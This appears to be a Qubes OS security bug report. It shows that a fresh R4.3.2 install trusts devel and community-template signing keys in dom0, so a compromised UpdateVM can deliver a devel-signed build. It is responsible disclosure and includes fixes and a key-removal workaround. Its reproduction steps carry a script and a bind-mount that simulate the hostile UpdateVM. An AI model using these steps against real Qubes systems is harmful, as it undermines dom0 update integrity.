### Qubes OS release

R4.3.2, installed from the ISO (`qubes-release-4.3-6.fc41`, `anaconda-core-41.35-3.fc41`)

### Brief summary

A compromised UpdateVM can get dom0 to accept a development build as an update on a fresh R4.3.2 install. The UpdateVM doesn't need the private devel key: it can send an existing build signed with that key. In my download-only test on an R4.3.2 dom0 with the keys of a fresh install, dom0 accepted a devel build from the UpdateVM and listed it as an upgrade. I didn't install it. The cause is that the installer imports the devel host key and the R4.3 community templates key into the dom0 RPM database.

### Steps to reproduce

1. In dom0 of a fresh R4.3.2 install, list the keys: `rpm -qa gpg-pubkey --qf '%{VERSION}  %{INSTALLTIME:date}  %{SUMMARY}\n'`
2. In the UpdateVM, download to `/tmp` a devel build that is newer than the package installed in dom0, for example `qubes-rpm-oxide-0.2.9-1.1.fc41.x86_64.rpm` from https://yum.qubes-os.org/devel/current-testing/host/fc41/rpm/
3. To stand in for a compromised UpdateVM, save this script in the UpdateVM as `/tmp/send.sh`:
   ```
   #!/bin/sh
   exec /usr/lib/qubes/qrexec-client-vm dom0 qubes.ReceiveUpdates /usr/lib/qubes/qfile-agent /tmp/qubes-rpm-oxide-0.2.9-1.1.fc41.x86_64.rpm
   ```
   Then, as root in the UpdateVM, make it executable and bind-mount it over the download script:
   ```
   chmod 755 /tmp/send.sh
   mount --bind /tmp/send.sh /usr/lib/qubes/qubes-download-dom0-updates.sh
   ```
4. In dom0, run `sudo qubes-dom0-update --clean --downloadonly -y`.
5. In dom0, look at the received file and its signature:
   ```
   ls /var/lib/qubes/updates/rpm/
   rpm -K /var/lib/qubes/updates/rpm/*.rpm
   rpm -qp --qf '%{RSAHEADER:pgpsig}\n' /var/lib/qubes/updates/rpm/*.rpm
   ```

I ran step 1 on a fresh ISO install, and steps 2 to 5 on a second R4.3.2 dom0. There I had first imported the same five keys with the command that the installer runs. The steps use `/tmp` where the test used a folder inside it.

### Expected behavior

dom0 trusts only the three keys that `qubes-release-4.3-6` imports by name, and it refuses the devel build.

### Actual behavior

Step 1 lists five keys. `b8d0b898` and `1cbe626c` are the two that no default dom0 repository file names:

```
e99d6ad1  Thu 10 Dec 2026 09:40:49 AM UTC  Fedora (41) <fedora-41-primary@fedoraproject.org> public key
7f3fada4  Thu 10 Dec 2026 09:40:50 AM UTC  Qubes OS Release 4.3 Signing Key public key
b8d0b898  Thu 10 Dec 2026 10:06:20 AM UTC  Qubes OS Release 4.3 Community Templates Signing Key public key
9baef944  Thu 10 Dec 2026 10:06:20 AM UTC  Qubes OS Release 4.3 Unstable Signing Key public key
1cbe626c  Thu 10 Dec 2026 10:06:20 AM UTC  Qubes OS Devel Host Packages Signing Key public key
```

In step 4, dom0 listed the devel build as an upgrade, and step 5 shows the received file with its devel signature. The test script kept the last 12 lines of step 4 and its exit code, and it put `received:` and `signed by key:` before two results of step 5. The lines below are from that log.

```
 Upgrading:          1 package
Complete!
qubes-rpm-oxide.x86_64 0.2.9-1.1.fc41 qubes-dom0-cached
qubes-dom0-update exit: 0
  received: qubes-rpm-oxide-0.2.9-1.1.fc41.x86_64.rpm
/var/lib/qubes/updates/rpm/qubes-rpm-oxide-0.2.9-1.1.fc41.x86_64.rpm: digests signatures OK
  signed by key: EdDSA/SHA256, Mon 22 Dec 2025 01:24:29 PM UTC, Key ID c7abbe591cbe626c
```

### Additional information

The installer imports every key file in `/etc/pki/rpm-gpg` in its `%post` script ([50-qubes.ks](https://github.com/QubesOS/qubes-anaconda/blob/e2a5faf52c0457d4d44524614924bf214336a375/50-qubes.ks#L3) in anaconda 41.35-3). Its command is `rpm --import /etc/pki/rpm-gpg/*`. The `qubes-release` package ships both extra key files there, but it imports only the three keys of the dom0 repositories by name. The fix for #8632 replaced a similar wildcard import in `qubes-release` with a list of key files.

Proposed fixes: QubesOS/qubes-anaconda#42 for new installs and QubesOS/qubes-qubes-release#38 for existing ones. QubesOS/qubes-core-admin-linux#254 is related.

Until a fix ships you can remove both keys in dom0. Keep `1cbe626c` if you installed `qubes-repo-devel` on purpose. `qvm-template` checks template signatures in a separate RPM database ([qvm_template.py](https://github.com/QubesOS/qubes-core-admin-client/blob/57a4b6c6baff05217abf071452da141e5a800f33/qubesadmin/tools/qvm_template.py#L778-L809) in `qubes-core-admin-client` 4.3.36).

```
sudo rpm -e gpg-pubkey-1cbe626c-6942a63f
sudo rpm -e gpg-pubkey-b8d0b898-663c8aa7
```

The [test record and logs](https://github.com/faycalbaklouti/qubes-os-security-lab/tree/779102089275f4e81626813a7795ce6e1fdd11d5/proofs/QubesOS__qubes-release-anaconda__extra-rpm-keys) include the key list of the fresh install and the update tests.

<details><summary>The update run on stock packages, on the second dom0 (host line and download listing cut; the test script kept only the last 12 lines of <code>qubes-dom0-update</code>)</summary>

```
=== environment
Qubes release 4.3.2 (R4.3)
updatevm: sys-firewall
qubes-release-4.3-6.fc41.noarch
qubes-core-dom0-linux-4.3.26-1.fc41.x86_64
qubes-rpm-oxide-0.2.9-1.fc41.x86_64
rpm-4.20.1-1.fc41.x86_64
dnf5-5.2.17.0-1.fc41.x86_64
dom0 rpmdb keys before (fresh-install set):
  1cbe626c  Qubes OS Devel Host Packages Signing Key public key
  7f3fada4  Qubes OS Release 4.3 Signing Key public key
  9baef944  Qubes OS Release 4.3 Unstable Signing Key public key
  b8d0b898  Qubes OS Release 4.3 Community Templates Signing Key public key
  e99d6ad1  Fedora (41) <fedora-41-primary@fedoraproject.org> public key

=== BEFORE: stock qubes-release-4.3-6, UpdateVM sends the devel build
 Upgrading:          1 package
 Replacing:          1 package

Total size of inbound packages is 276 KiB. Need to download 0 B.
After this operation, 5 KiB extra will be used (install 913 KiB, remove 908 KiB).
The operation will only download packages for the transaction.
[1/1] qubes-rpm-oxide-0:0.2.9-1.1.fc41. 100% |   0.0   B/s |   0.0   B |  00m00s
>>> Already downloaded
--------------------------------------------------------------------------------
[1/1] Total                             100% |   0.0   B/s |   0.0   B |  00m00s
Complete!
qubes-rpm-oxide.x86_64 0.2.9-1.1.fc41 qubes-dom0-cached
qubes-dom0-update exit: 0
  received: qubes-rpm-oxide-0.2.9-1.1.fc41.x86_64.rpm
/var/lib/qubes/updates/rpm/qubes-rpm-oxide-0.2.9-1.1.fc41.x86_64.rpm: digests signatures OK
  signed by key: EdDSA/SHA256, Mon 22 Dec 2025 01:24:29 PM UTC, Key ID c7abbe591cbe626c
```

</details>

Models used: finding by Claude Fable 5.2, verification by Claude Opus 5.5 and Gemini 4 Carbon, review by Claude Opus 5.5, GPT 6.3 Astra, Gemini 4 Carbon and Gemini 4 Neon, text by Claude Fable 5.2 and Claude Opus 5.5.

Written with AI assistance.
